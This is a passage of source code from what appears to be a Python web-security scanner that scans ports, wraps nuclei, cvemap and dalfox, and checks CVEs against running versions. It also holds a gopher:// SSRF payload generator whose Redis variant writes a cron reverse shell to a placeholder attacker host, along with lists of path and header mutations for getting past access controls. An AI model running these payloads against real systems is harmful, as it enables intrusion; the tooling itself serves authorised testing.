    sem = asyncio.Semaphore(concurrency)
    async def guarded(p):
        async with sem:
            return await _probe_port(host, p, timeout)
    results = await asyncio.gather(*[guarded(p) for p in ports], return_exceptions=True)
    return [r for r in results if isinstance(r, tuple)]


def _resolve_ports(spec):
    spec = (spec or "").strip().lower()
    if spec in ("", "top100"):
        return TOP_100_PORTS
    if spec == "top1000":
        return TOP_1000_PORTS
    ports = []
    for tok in re.split(r"[\s,]+", spec):
        if not tok:
            continue
        if tok.isdigit():
            ports.append(int(tok))
        elif "-" in tok:
            a, _, b2 = tok.partition("-")
            if a.isdigit() and b2.isdigit():
                ports += list(range(int(a), int(b2) + 1))
    return sorted(set(p for p in ports if 0 < p < 65536)) or TOP_100_PORTS


def scan_ports(host, spec="top100", timeout=2.0, concurrency=200):
    """TCP connect-scan a single host. Returns findings for open ports (+banners).
    Connect-scan only (no SYN/raw sockets) so it needs no privileges."""
    ports = _resolve_ports(spec)
    host = re.sub(r'^https?://', '', str(host)).split('/')[0].split(':')[0]
    try:
        open_ports = asyncio.run(_scan_host_ports(host, ports, timeout, concurrency))
    except Exception:
        return []
    findings = []
    for port, banner in sorted(open_ports):
        svc = PORT_SERVICE_HINTS.get(port, "unknown")
        risky = port in RISKY_PORTS
        sev = "Medium" if risky else "Info"
        b = f" Banner: {banner[:120]}" if banner else ""
        findings.append({"severity": sev, "category": "open-port",
            "title": f"Open port {port}/tcp ({svc}) on {host}",
            "url": f"{host}:{port}",
            "evidence": f"TCP connect succeeded on {port}/{svc}.{b}"
                        + (" This management/DB port should not be internet-exposed." if risky else ""),
            "command": f"nmap -sV -p{port} {host}",
            "remediation": ("Firewall this port off the internet; bind the service to localhost/VPN."
                            if risky else "Confirm this service is meant to be internet-exposed."),
            "port": port, "service": svc, "banner": banner[:200]})
    return findings


# ══════════════════════════════════════════════════════════════════════════════
# v5.6 — NATIVE GOPHER PAYLOAD GENERATOR (replaces the Python-2 "Gopherus")
# Turns an SSRF that can speak gopher:// into RCE/abuse against back-end services.
# Pure stdlib, Python 3. Payloads are the widely-published community techniques.
# ══════════════════════════════════════════════════════════════════════════════
def _gopher_wrap(lines, host, port):
    """CRLF-join protocol lines, URL-encode, prefix gopher://host:port/_ ."""
    raw = "\r\n".join(lines) + "\r\n"
    return f"gopher://{host}:{port}/_" + quote(raw, safe="")


GOPHER_SERVICES = ("redis", "redis-rev", "memcached", "smtp", "fastcgi", "mysql", "zabbix")


def make_gopher_payload(service, host="127.0.0.1", port=None,
                        rhost="ATTACKER", rport="4444", cmd="id", mail_to="root@localhost"):
    """Return a gopher:// SSRF payload string for a back-end service, or a dict of
    several when a service has variants. Edit ATTACKER/port before use."""
    service = (service or "").lower()
    if service in ("redis", "redis-rev"):
        port = port or 6379
        # NOTE: real newline bytes (0x0A) around the cron line — they URL-encode to
        # %0A so the written crontab parses. Literal "\\n" text would break cron.
        if service == "redis-rev":
            job = (f"\n\n\n*/1 * * * * /bin/bash -c 'bash -i >& "
                   f"/dev/tcp/{rhost}/{rport} 0>&1'\n\n\n")
            path, fname = "/var/spool/cron/", "root"     # Debian: /var/spool/cron/crontabs
        else:
            job = f"\n\n\n*/1 * * * * /bin/bash -c '{cmd}'\n\n\n"
            path, fname = "/var/spool/cron/", "root"
        lines = ["flushall", f'set 1 "{job}"', f"config set dir {path}",
                 f"config set dbfilename {fname}", "save"]
        return _gopher_wrap(lines, host, port)
    if service == "memcached":
        port = port or 11211
        # inject a key; memcached reflected into a PHP object cache can escalate
        lines = ["set pwn 0 0 1", "1", "get pwn"]
        return _gopher_wrap(lines, host, port)
    if service == "smtp":
        port = port or 25
        lines = [f"HELO {rhost}", f"MAIL FROM:<attacker@{rhost}>",
                 f"RCPT TO:<{mail_to}>", "DATA",
                 "Subject: SSRF-SMTP", "", "Sent via SSRF→gopher→SMTP.", ".", "QUIT"]
        return _gopher_wrap(lines, host, port)
    if service == "zabbix":
        port = port or 10051
        return _gopher_wrap(['{"request":"command","params":"' + cmd + '"}'], host, port)
    if service in ("fastcgi", "mysql"):
        # these need a crafted BINARY protocol frame — not safely templated inline.
        return {"note": f"{service} gopher payloads are binary-framed; use SSRFmap "
                        f"(python3 SSRFmap/ssrfmap.py -r req.txt -p url -m {service})."}
    return {"error": f"unknown gopher service '{service}'. Known: {', '.join(GOPHER_SERVICES)}"}


def run_nuclei(target: str, out_dir: Path, include_cve: bool = True,
               update_templates: bool = False) -> list:
    findings = []
    nuclei_path = tool_path("nuclei") or ""
    if not nuclei_path:
        return [{"error":"nuclei not found — install: go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"}]
    # Grab the newest CVE/exposure templates first ("check all CVE + new ones").
    if update_templates:
        try:
            subprocess.run([nuclei_path, "-update-templates"], timeout=180, capture_output=True)
        except Exception:
            pass
    out_file = out_dir / "nuclei_output.jsonl"
    # OAST (interactsh) left ENABLED — it powers nuclei's blind SSRF/RCE/OOB
    # templates, which are among its highest-value checks. The old code passed
    # -no-interactsh, silently disabling all of them.
    # 'cve' tag added so nuclei's full CVE template set runs (the canonical
    # "check with all CVEs" engine) alongside the config/exposure checks.
    tags = "misconfig,exposure,config,headers,ssl,file,token,generic"
    if include_cve:
        tags += ",cve,osint,default-login,takeover,intrusive"
    cmd = [nuclei_path, "-u", target,"-tags",tags,
           "-severity","critical,high,medium,low,info","-jsonl","-o",str(out_file),"-silent",
           "-rl",str(int(HTTP_CFG["rate"]) or 50),"-c",str(HTTP_CFG["threads"])]
    try:
        subprocess.run(cmd, timeout=600, capture_output=True)
        if out_file.exists():
            for line in out_file.read_text().splitlines():
                try:
                    n = json.loads(line)
                    findings.append({"severity":n.get("info",{}).get("severity","info").capitalize(),
                        "category":"nuclei","title":n.get("info",{}).get("name","nuclei finding"),
                        "url":n.get("matched-at",target),"detail":n.get("info",{}).get("description",""),
                        "command":f"nuclei -u {target} -id {n.get('template-id','')}",
                        "remediation":n.get("info",{}).get("remediation","")})
                except Exception: pass
    except subprocess.TimeoutExpired:
        findings.append({"error":"nuclei timed out (600s) — narrow scope or lower -rl"})
    except Exception as e:
        findings.append({"error":str(e)})
    return findings


def run_cvemap(keywords, limit: int = 15) -> list:
    """Enrich with ProjectDiscovery's `cvemap` CLI (if installed): query the CVE
    database by product keyword. Optional external tool; silent no-op if absent.
    Returns LEAD-labelled findings (cvemap is keyword-based, not a version proof)."""
    cvemap_path = tool_path("cvemap")
    if not cvemap_path:
        return [{"error": "cvemap not found — install: go install "
                 "github.com/projectdiscovery/cvemap/cmd/cvemap@latest"}]
    findings, seen = [], set()
    for kw in list(keywords)[:10]:
        try:
            r = subprocess.run([cvemap_path, "-product", str(kw), "-j", "-silent",
                                "-limit", str(limit)],
                               capture_output=True, text=True, timeout=60)
        except Exception:
            continue
        out = (r.stdout or "").strip()
        if not out:
            continue
        try:
            rows = json.loads(out)
            if isinstance(rows, dict):
                rows = rows.get("results", []) or [rows]
        except Exception:
            continue
        for row in rows:
            cid = row.get("cve_id") or row.get("id") or ""
            if not cid or cid in seen:
                continue
            seen.add(cid)
            sev = (row.get("severity") or "").capitalize() or "Info"
            if sev not in SEV_ORDER:
                sev = "Info"
            is_kev = bool(row.get("is_kev") or row.get("kev"))
            findings.append({"severity": sev, "category": "cvemap-lead",
                "title": f"{cid} — cvemap match for '{kw}'" + ("  🔥KEV" if is_kev else ""),
                "url": f"https://nvd.nist.gov/vuln/detail/{cid}",
                "evidence": f"cvemap CVE-DB match for detected product '{kw}'. LEAD ONLY — "
                            "confirm the running version is affected before claiming.",
                "command": f"cvemap -id {cid} -j", "kev": is_kev,
                "remediation": f"Verify the version and patch per the {cid} advisory."})
    return findings


def parse_dalfox_output(text: str, min_confidence: float = 0.8) -> list:
    findings = []
    block_re = re.compile(r'\((\d+)\)\s+(\S+)\s+\[(\w+)\]\s*\n.*?url\s*:\s*(\S+)\s*\n.*?context\s*:\s*(\S+)\s*\n.*?payload\s*:\s*(.+?)\s*\n.*?confidence\s*:\s*([\d.]+)', re.DOTALL)
    by_param: dict = {}
    for m in block_re.finditer(text):
        idx, param, method, url, ctx, payload, conf_str = m.groups()
        try: conf = float(conf_str)
        except (ValueError, TypeError): conf = 0.0
        if conf < min_confidence: continue
        key = param.lower()
        if key not in by_param:
            by_param[key] = {"param":param,"method":method,"url":url,"context":ctx,"confidence":conf,"payloads":[],"poc_urls":[]}
        by_param[key]["payloads"].append(payload.strip())
        by_param[key]["confidence"] = max(by_param[key]["confidence"], conf)
    for key, info in by_param.items():
        conf = info["confidence"]
        sev = "High" if conf >= 1.4 else ("Medium" if conf >= 1.0 else "Low")
        findings.append({"severity":sev,"category":"xss-dalfox","title":f"DOM XSS — param '{info['param']}' [{info['method']}] (conf {conf:.2f})",
            "url":info["url"].split("?")[0],"evidence":f"Parameter: {info['param']} | Payloads: {len(info['payloads'])} | Sample: {info['payloads'][0][:120]}",
            "command":f"# PoC: {info['poc_urls'][0] if info['poc_urls'] else info['url']}",
            "remediation":"Sanitise param values before DOM insertion; use textContent; enforce strict CSP"})
    return findings

def parse_nuclei_jsonl(text: str) -> list:
    findings, seen = [], set()
    for line in text.splitlines():
        line = line.strip()
        if not line: continue
        try: n = json.loads(line)
        except json.JSONDecodeError: continue
        tid = n.get("template-id",""); murl = n.get("matched-at","")
        key = f"{tid}:{murl}"
        if key in seen: continue
        seen.add(key)
        info = n.get("info",{}); sev = info.get("severity","info").capitalize()
        findings.append({"severity":sev,"category":"nuclei","title":info.get("name",tid),"url":murl,
            "evidence":info.get("description","")[:200],"command":f"nuclei -u {murl.split('?')[0]} -id {tid}",
            "remediation":info.get("remediation","")})
    return findings

def _norm_body(raw: bytes) -> str:
    """Letters-only, lowercased, length-capped signature of a body.
    Two responses with the same signature are the 'same page' regardless of the
    path echoed into them — this is how we detect SPA / catch-all responses."""
    txt = raw[:8000].decode("utf-8", errors="replace").lower()
    return re.sub(r"[^a-z]", "", txt)[:2000]

_ERROR_BODY_RE = re.compile(
    r'("status(code)?"\s*:\s*[45]\d\d|'          # {"statuscode":404 ...}
    r'"error"\s*:\s*(true|"not\s*found")|'        # {"error":"not found"}
    r'\b404\b.{0,15}not\s*found|'                 # 404 Not Found
    r'page\s+not\s+found|'
    r'\bnginx\b.{0,40}(not\s*found|bad\s*gateway|forbidden))', re.I)

# ══════════════════════════════════════════════════════════════════════════════
# v5.4 — VERSION-AWARE CVE VERIFICATION
# The core accuracy fix. A product fingerprint is only a *lead*; this turns it
# into a verdict by reading the running version and comparing it to the vulnerable
# range. If the version cannot be read unauthenticated (common on hardened
# targets) the finding is honestly downgraded to a LOW lead — never a Critical
# over-claim. Reused by check_cve_fingerprints() and the NVD feed.
# ══════════════════════════════════════════════════════════════════════════════
try:                                                    # optional, better parsing
    from packaging.version import Version as _PkgVersion
except Exception:                                       # stdlib-only fallback
    _PkgVersion = None

_VER_RE = re.compile(r'(\d+(?:\.\d+){0,3}(?:[.\-]?(?:rc|beta|alpha|b|a|p)\d+)?)', re.I)


def parse_version(s):
    """Parse a messy version string into a comparable key, or None.

    Returns a (kind, value) pair so that two keys produced by this same function
    compare correctly: ("pkg", packaging.Version) when `packaging` is installed,
    else ("tup", tuple-of-ints). Mixing kinds never happens because both the
    running version and every range bound pass through here identically."""
    if s is None:
        return None
    m = _VER_RE.search(str(s))
    if not m:
        return None
    raw = m.group(1)
    if _PkgVersion is not None:
        try:
            return ("pkg", _PkgVersion(raw))
        except Exception:
            pass
    nums = re.findall(r'\d+', raw)
    if not nums:
        return None
    return ("tup", tuple(int(x) for x in nums[:4]))


def _ver_cmp(a, b):
    """Compare two parse_version() keys of the same kind → -1 / 0 / 1."""
    ka, va = a
    kb, vb = b
    if ka == "tup" and kb == "tup":
        n = max(len(va), len(vb))
        va = va + (0,) * (n - len(va))
        vb = vb + (0,) * (n - len(vb))
    return (va > vb) - (va < vb)


def version_in_range(ver_str, ranges):
    """Decide whether a running version falls in a vulnerable range.

    Returns True / False / None, where None means "cannot tell" (no version, an
    unparseable version, or a CVE whose exact range is not encoded — ranges == []).
    ranges == None means "not a version CVE" and also yields None here (callers
    treat that separately as an exposure)."""
    if not ranges:                      # None or [] → cannot determine
        return None
    pv = parse_version(ver_str)
    if pv is None:
        return None
    for rng in ranges:
        ok = True
        for op, bound in rng.items():
            pb = parse_version(bound)
            if pb is None:
                continue
            c = _ver_cmp(pv, pb)
            if   op == "ge" and not (c >= 0): ok = False
            elif op == "gt" and not (c >  0): ok = False
            elif op == "le" and not (c <= 0): ok = False
            elif op == "lt" and not (c <  0): ok = False
            elif op == "eq" and not (c == 0): ok = False
            if not ok:
                break
        if ok:
            return True
    return False


def _fmt_ranges(ranges):
    """Human-readable rendering of a ranges spec for evidence strings."""
    if ranges is None:
        return "n/a"
    if ranges == []:
        return "range unspecified (verify manually)"
    sym = {"ge": "≥", "gt": ">", "le": "≤", "lt": "<", "eq": "="}
    parts = []
    for r in ranges:
        parts.append(" ".join(f"{sym.get(op, op)}{b}" for op, b in r.items()))
    return " OR ".join(parts)


# product → [ (path|None, where['header'|'json'|'body'], regex) ] — HIGH PRECISION
# only. path None reuses the already-fetched fingerprint response. We deliberately
# list a product here ONLY when the running version is reliably readable
# unauthenticated; otherwise the verdict falls back to a LOW lead (correct & honest).
PRODUCT_VERSION_EXTRACTORS = {
    "Jenkins": [
        (None,     "header", r'x-jenkins:\s*v?([0-9]+\.[0-9]+(?:\.[0-9]+)?)'),
        ("/login", "header", r'x-jenkins:\s*v?([0-9]+\.[0-9]+(?:\.[0-9]+)?)'),
    ],
    "Grafana": [
        ("/api/health", "json", r'"version"\s*:\s*"([0-9]+\.[0-9]+\.[0-9]+)'),
    ],
    "Atlassian Confluence": [
        (None, "body", r'Confluence\s+([0-9]+\.[0-9]+\.[0-9]+)'),
        ("/",  "body", r'Confluence\s+([0-9]+\.[0-9]+\.[0-9]+)'),
    ],
}


def extract_product_version(base_url, product, fallback_text="", fallback_headers=None):
    """Best-effort read of a product's running version from an unauthenticated
    response. Returns a version string or None. Only high-precision sources are
    used (see PRODUCT_VERSION_EXTRACTORS) so a hit is trustworthy."""
    extractors = PRODUCT_VERSION_EXTRACTORS.get(product)
    if not extractors:
        return None
    base = base_url.rstrip("/")
    for path, where, pat in extractors:
        text = ""
        if path is None:
            if where == "header":
                h = norm_headers(fallback_headers or {})
                text = " ".join(f"{k}: {v}" for k, v in h.items())
            else:
                text = fallback_text or ""
        else:
            try:
                st, h, b = http_get(base + path, follow=False, timeout=8)
            except Exception:
                continue
            if where == "header":
                text = " ".join(f"{k}: {v}" for k, v in norm_headers(h).items())
            else:
                text = b.decode("utf-8", "replace")
        if not text:
            continue
        m = re.search(pat, text, re.I)
        if m:
            return m.group(1)
    return None


# ── CISA Known Exploited Vulnerabilities catalogue (authoritative KEV source) ──
CISA_KEV_URL = ("https://www.cisa.gov/sites/default/files/feeds/"
                "known_exploited_vulnerabilities.json")
_KEV_CACHE = {"ids": None, "ts": 0.0}


def fetch_kev_catalog(out_dir=None, ttl=86400):
    """Return a set of CVE ids on the CISA KEV catalogue. Cached in memory and
    (when out_dir is given) on disk under <out_dir>/.cache/kev.json. Returns an
    empty set on any failure so callers degrade gracefully (offline-safe)."""
    now = time.time()
    if _KEV_CACHE["ids"] is not None and (now - _KEV_CACHE["ts"] < ttl):
        return _KEV_CACHE["ids"]
    cache_file = None
    if out_dir:
        try:
            cdir = os.path.join(str(out_dir), ".cache")
            os.makedirs(cdir, exist_ok=True)
            cache_file = os.path.join(cdir, "kev.json")
            if os.path.exists(cache_file) and (now - os.path.getmtime(cache_file) < ttl):
                with open(cache_file, "r") as f:
                    ids = set(json.load(f))
                _KEV_CACHE.update(ids=ids, ts=now)
                return ids
        except Exception:
            cache_file = None
    ids = set()
    try:
        st, _h, body = http_get(CISA_KEV_URL, timeout=20)
        if st == 200:
            data = json.loads(body.decode("utf-8", "replace"))
            ids = {v.get("cveID", "") for v in data.get("vulnerabilities", []) if v.get("cveID")}
            if cache_file:
                try:
                    with open(cache_file, "w") as f:
                        json.dump(sorted(ids), f)
                except Exception:
                    pass
    except Exception:
        pass
    _KEV_CACHE.update(ids=ids, ts=now)
    return ids


def check_cve_fingerprints(base_url: str, kev_ids=None) -> list:
    """Fingerprint known-vulnerable products — with aggressive FP suppression.

    Kills the three classic false positives: (1) catch-all 404 JSON/HTML that
    echoes the requested path (so '/moveit/' 'matches' 'MOVEit'); (2) SPA index
    served for every path; (3) weak keywords matching as substrings ('nable' in
    'enable'). We only flag when a REAL product page answers — not an error page."""
    findings = []
    base = base_url.rstrip("/")

    # ── per-host baseline: hit a random path to learn the catch-all response ──
    rnd = "/zz" + "".join(random.choices(string.ascii_lowercase, k=14)) + "zz"
    base_status, base_sig = None, None
    try:
        bs, _bh, bb = http_get(base + rnd, follow=False, timeout=8)
        base_status, base_sig = bs, _norm_body(bb)
    except Exception:
        pass

    for check in CVE_CHECKS:
        hit = None
        for path in check["paths"]:
            url = base + path
            try:
                status, hdrs, body = http_get(url, follow=False, timeout=8)
            except Exception:
                continue

            # 1) reject hard error / not-found statuses outright
            if status in (404, 410) or status >= 500:
                continue
            # 1b) reject 3xx redirects: a product page is a 200 (or a 401/403
            #     login), never a redirect. A 308/301 to add a trailing slash puts
            #     the requested path in the Location header, which otherwise makes
            #     '/moveit/' 'match' MOVEit. (Fixed the v4.8 cody.fluttercee FP.)
            if 300 <= status < 400:
                continue

            decoded = body[:8000].decode("utf-8", errors="replace").lower()
            sig = _norm_body(body)

            # 2) reject catch-all: same body signature as the random baseline
            if base_sig and sig == base_sig and (base_status is None or status == base_status):
                continue
            # 3) reject bodies that announce themselves as errors / not-found
            if _ERROR_BODY_RE.search(decoded):
                continue

            # 4) strip the echoed request path so path-echo can't match keywords —
            #    from BODY *and* headers (e.g. a reflected Location: /moveit/).
            variants = {path.lower(), unquote(path).lower()}
            variants |= {seg for p in list(variants) for seg in re.split(r"[/_.\-]", p) if len(seg) > 3}
            h = norm_headers(hdrs)
            header_str = " ".join(f"{k}: {v}" for k, v in h.items()).lower()
            text = decoded + " " + header_str
            for v in sorted(variants, key=len, reverse=True):
                if v:
                    text = text.replace(v, " ")

            # 5) match keywords with word boundaries (no substring bleed)
            for keyword in check["match"]:
                k = keyword.lower()
                if re.search(r"(?<![a-z0-9])" + re.escape(k) + r"(?![a-z0-9])", text):
                    snippet = decoded[:200].replace("\n", " ").strip()
                    hit = (url, keyword, snippet, status)
                    break
            if hit:
                break

        if hit:
            url, matched_on, matched_body, status = hit
            product = check["product"]
            cid     = check["cve"]
            ranges  = check.get("ranges", [])
            is_cve  = bool(re.match(r'CVE-\d{4}-\d+$', str(cid)))

            # (A) exposure / info entries (ranges None): the fingerprint IS the
            #     finding. No version claim is made, so no over-claim is possible.
            if ranges is None or not is_cve:
                findings.append({"severity": check["severity"],
                    "category": check.get("category", "exposure"),
                    "title": (f"{product} — {cid}" if is_cve
                              else f"{product} exposed" if cid in ("INFO", "EXPOSED", "")
                              else f"{product} — {cid}"),
                    "url": url,
                    "evidence": (f"Fingerprint '{matched_on}' in a live {status} response "
                                 f"(not a 404/catch-all). {check.get('detail','')} "
                                 f"Body: {matched_body[:120]}"),
                    "command": f'curl -si "{url}"', "remediation": check["remediation"]})
                continue

            # (B) version-dependent CVE: read the running version and decide.
            ver     = extract_product_version(base, product, fallback_text=matched_body)
            verdict = version_in_range(ver, ranges)      # True / False / None
            kev     = bool((kev_ids and cid in kev_ids) or check.get("kev"))
            kev_tag = "  🔥KEV(actively exploited)" if kev else ""
            rng_s   = _fmt_ranges(ranges)

            if verdict is True:
                findings.append({"severity": check["severity"], "category": "cve-confirmed",
                    "title": f"{cid} — {product} (version-confirmed vulnerable: {ver}){kev_tag}",
                    "url": url, "kev": kev, "version": ver,
                    "evidence": (f"Running {product} {ver} IS within the vulnerable range "
                                 f"({rng_s}). Fingerprint '{matched_on}' on a live {status}. "
                                 f"{check.get('detail','')}"),
                    "command": f'curl -si "{url}"', "remediation": check["remediation"]})
            elif verdict is False:
                findings.append({"severity": "Info", "category": "cve-cleared",
                    "title": f"{product} present (running {ver}) — NOT in {cid} vulnerable range",
                    "url": url, "version": ver,
                    "evidence": (f"Detected {product} {ver}; {cid} affects {rng_s}. The running "
                                 f"version appears patched/unaffected — no CVE finding is claimed. "
                                 f"(Reported as Info so you can see it was checked.)"),
                    "command": f'curl -si "{url}"',
                    "remediation": "No action for this CVE on this version; keep patched."})
            else:   # verdict is None → cannot confirm → honest LOW lead
                why = (f"running version {ver} was read but {cid}'s exact range is not encoded "
                       f"here — confirm against the advisory"
                       if ver else
                       f"the running version could NOT be read unauthenticated")
                findings.append({"severity": "Low", "category": "cve-lead",
                    "title": f"LEAD — {product} detected, version unconfirmed ({cid}?){kev_tag}",
                    "url": url, "kev": kev, "version": ver,
                    "evidence": (f"{product} fingerprinted via '{matched_on}' on a live {status}, but "
                                 f"{why}. {cid} affects {rng_s}. VERIFY the version before claiming — "
                                 f"do not report as a confirmed CVE as-is. {check.get('detail','')}"),
                    "command": f'curl -si "{url}"   # then confirm version vs advisory / CISA KEV',
                    "remediation": check["remediation"]})
    return findings

# ══════════════════════════════════════════════════════════════════════════════
# v5.1 — LIVE CVE FEED (fresh CVEs from NVD, keyed to detected technology)
# Queries the public NVD API 2.0 by product keyword. Only generic product names
# leave the host (e.g. "nginx") — never the target identity. Graceful on failure.
# ══════════════════════════════════════════════════════════════════════════════
NVD_API = "https://services.nvd.nist.gov/rest/json/cves/2.0"
# tech tokens we will NOT send to NVD (too generic → noise)
_CVE_FEED_STOPWORDS = {"html", "http", "https", "json", "api", "web", "server",
                       "javascript", "css", "cdn", "cache", "unknown", "static"}

# Client-side / build-time libraries. These compile to a static asset served off a
# CDN and run in the BROWSER, not on the origin — a server-side CVE "matched" to one
# of these keywords is, by construction, a different product that merely contains the
# word. Never run the server-CVE feed for them (this is the 'tailwind CVSS 9.8' bug).
_CVE_FEED_CLIENT_SIDE = {
    "tailwind", "tailwindcss", "bootstrap", "jquery", "react", "reactdom", "vue",
    "angular", "angularjs", "svelte", "preact", "ember", "backbone", "lodash",
    "underscore", "moment", "dayjs", "axios", "d3", "chartjs", "chart.js", "popper",
    "swiper", "gsap", "alpine", "alpinejs", "htmx", "fontawesome", "font-awesome",
    "webpack", "vite", "rollup", "parcel", "babel", "modernizr", "normalize",
}
# Edge / CDN / WAF tokens. We detect these by their fingerprint, never by a version,
# so a keyword CVE match against a site merely sitting BEHIND them is pure noise
# (the 'cloudflare CVSS 8.9' bug). Version-gated CVE_CHECKS still cover them properly.
_CVE_FEED_INFRA = {
    "cloudflare", "akamai", "fastly", "cloudfront", "incapsula", "imperva",
    "sucuri", "varnish", "stackpath", "keycdn", "azure", "amazon", "aws", "gcp",
}
_CVE_FEED_SKIP = _CVE_FEED_STOPWORDS | _CVE_FEED_CLIENT_SIDE | _CVE_FEED_INFRA


def _cvss_severity(metrics: dict) -> tuple:
    """Extract (score, label) from an NVD metrics object, preferring CVSS v3.1."""
    for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
        arr = metrics.get(key) or []
        if arr:
            data = arr[0].get("cvssData", {})
            score = data.get("baseScore", 0.0)
            sev = (arr[0].get("baseSeverity") or data.get("baseSeverity") or "").capitalize()
            if not sev:
                sev = ("Critical" if score >= 9 else "High" if score >= 7
                       else "Medium" if score >= 4 else "Low")
            return float(score or 0), sev
    return 0.0, "Info"


def fetch_cves_for_tech(keyword: str, since_year: int = 2023, limit: int = 8) -> list:
    """Return recent CVE leads for a product keyword from the live NVD feed."""
    out = []
    kw = keyword.strip()
    if not kw or kw.lower() in _CVE_FEED_SKIP or len(kw) < 3:
        return out
    try:
        url = f"{NVD_API}?keywordSearch={quote(kw)}&resultsPerPage=20"
        st, _, body = http_get(url, timeout=15)
        if st != 200:
            return out
        data = json.loads(body.decode("utf-8", "replace"))
    except Exception:
        return out
    vulns = data.get("vulnerabilities", []) or []
    rows = []
    for v in vulns:
        cve = v.get("cve", {})
        cid = cve.get("id", "")
        published = cve.get("published", "") or ""
        try:
            year = int(published[:4])
        except Exception:
            year = 0
        if year < since_year:
            continue
        desc = ""
        for d in cve.get("descriptions", []):
            if d.get("lang") == "en":
                desc = d.get("value", ""); break
        # NVD keyword search matches the whole record; a hit whose description does
        # not actually name the product is a different product that merely co-occurs
        # with the word (e.g. a CVE that mentions "cloudflare" in passing). Drop it.
        if kw.lower() not in desc.lower():
            continue
        score, sev = _cvss_severity(cve.get("metrics", {}) or {})
        rows.append((year, score, cid, sev, desc))
    rows.sort(key=lambda r: (r[0], r[1]), reverse=True)
    for year, score, cid, sev, desc in rows[:limit]:
        # An unconfirmed keyword lead is NOT a Critical/High finding. The product is
        # fingerprinted but the VERSION was never read, so vulnerability is unproven.
        # Surface it at Info with the real CVSS in the text, so it stops inflating the
        # severity counts while still giving the hunter a lead to verify by hand.
        out.append({"severity": "Info", "category": "cve-feed",
            "title": f"{cid} — unconfirmed lead for detected tech '{kw}' (NVD CVSS {score}, {sev})",
            "url": f"https://nvd.nist.gov/vuln/detail/{cid}",
            "detail": f"NVD {year}: {desc[:240]}",
            "evidence": f"Fetched live from NVD for keyword '{kw}'. LEAD ONLY, NOT A FINDING — the "
                        f"running VERSION was never read, so {cid} is unproven here. Confirm the "
                        "exact product+version is in use and the endpoint is actually vulnerable "
                        "before reporting anything.",
            "command": f"nuclei -u <TARGET> -id {cid}   # or search nuclei-templates/ for {cid}",
            "remediation": f"Verify the running version; patch per the {cid} advisory."})
    return out


def run_cve_feed(result: "ScanResult", max_keywords: int = 10) -> list:
    """Pull fresh CVE leads for every unique detected technology token."""
    keywords = set()
    for techs in (result.technologies or {}).values():
        for t in techs:
            # split "nginx 1.18" → "nginx"; keep product words only
            tok = re.split(r"[\s/]+", str(t))[0].strip().lower()
            if tok and tok not in _CVE_FEED_STOPWORDS and len(tok) >= 3:
                keywords.add(tok)
    findings, seen = [], set()
    for kw in list(keywords)[:max_keywords]:
        for f in fetch_cves_for_tech(kw):
            if f["title"].split(" ")[0] not in seen:
                seen.add(f["title"].split(" ")[0])
                findings.append(f)
    return findings


# ── NEW (v4.0): Cache-poisoning / Host-override reflection ────────────────────
CACHE_POISON_HEADERS = [
    ("X-Forwarded-Host",   "cachepoison.example.com"),
    ("X-Host",             "cachepoison.example.com"),
    ("X-Forwarded-Server", "cachepoison.example.com"),
    ("X-Forwarded-Scheme", "nothttps"),
]

# ══════════════════════════════════════════════════════════════════════════════
# v4.6: unauthenticated access-control-bypass + TLS downgrade
# (generalised from an authorised engagement — dot-encoding/..; path-normalisation
#  WAF bypass, X-Forwarded-* spoofing, 307→http. NO login / cookies / session.)
# ══════════════════════════════════════════════════════════════════════════════

def path_bypass_variants(path: str) -> list:
    """Path-normalisation mutations used to bypass edge/WAF path ACLs.

    Deduplicated, order-preserving. Based on the %2e / ..; / //-style tricks
    (Kettle path-normalisation, nginx/CF edge-vs-origin parsing differentials).
    """
    p = path if path.startswith("/") else "/" + path
    seg = p.lstrip("/")
    variants = [
        # ── original v4.x set (kept first; pinned by tests) ──────────────────
        "/%2e/" + seg,
        "/" + seg + "/..;/",
        "/" + seg + "%2f",
        "/." + seg,
        "//" + seg,
        "/%2e" + seg,
        "/" + seg + "/.",
        "/" + seg + "..;/",
        "/;/" + seg,
        "/" + seg + "%00",
        # ── v5.0: expanded 403-bypass path matrix ────────────────────────────
        # trailing-char / normalisation tricks the edge ACL splits on
        "/" + seg + "/",
        "/" + seg + "//",
        "/" + seg + "/.",
        "/" + seg + "/./",
        "/" + seg + "?",
        "/" + seg + "??",
        "/" + seg + "#",
        "/" + seg + ".json",
        "/" + seg + ".html",
        "/" + seg + "~",
        "/" + seg + "%20",
        "/" + seg + "%09",
        "/" + seg + "%2e",
        "/" + seg + "%23",
        # leading / embedded separators + path-param (;) tricks
        "/./" + seg,
        "/%2e/%2e/" + seg,
        "/;" + seg,
        "/" + seg + ";/",
        "/" + seg + ";foo=bar",
        "/.;/" + seg,
        "/..;/" + seg,
        # dot-segment / double-encoding (edge-vs-origin parser differential)
        "/%252e/" + seg,
        "/%c0%ae%c0%ae/" + seg,          # overlong UTF-8 ../
        "/..%2f" + seg,
        "/%2e%2e%2f" + seg,
        # case + tab/CR injection into the first segment
        "/" + seg.upper() if seg else "/",
        "/\t" + seg,
        "/" + seg + "\t",
    ]
    seen, out = set(), []
    for v in variants:
        if v not in seen:
            seen.add(v); out.append(v)
    return out


# Header sets that frequently bypass IP/host-based access control on an origin
# that trusts a fronting proxy. Each is tried against a 401/403 endpoint.
HEADER_BYPASS_SETS = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Forwarded-Host": "localhost"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Original-URL": "/"},
    {"X-Rewrite-URL": "/"},
    {"X-Forwarded-Proto": "http"},
]

# v5.0: extra single-header spoofs (kept out of HEADER_BYPASS_SETS so that list
# stays single-header-dicts for the pinned test; these are merged in at runtime).
HEADER_BYPASS_EXTRA = [
    {"X-Forwarded-For": "10.0.0.1"},
    {"X-Forwarded-For": "192.168.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Host": "localhost"},
    {"X-Forwarded-Server": "localhost"},
    {"Forwarded": "for=127.0.0.1;host=localhost;proto=http"},
    {"X-ProxyUser-Ip": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},          # Akamai/Cloudflare trusted header
    {"CF-Connecting-IP": "127.0.0.1"},
    {"X-Original-URL": "%2f"},
    {"Referer": "https://localhost/"},
    {"X-Forwarded-Host": "127.0.0.1"},
]

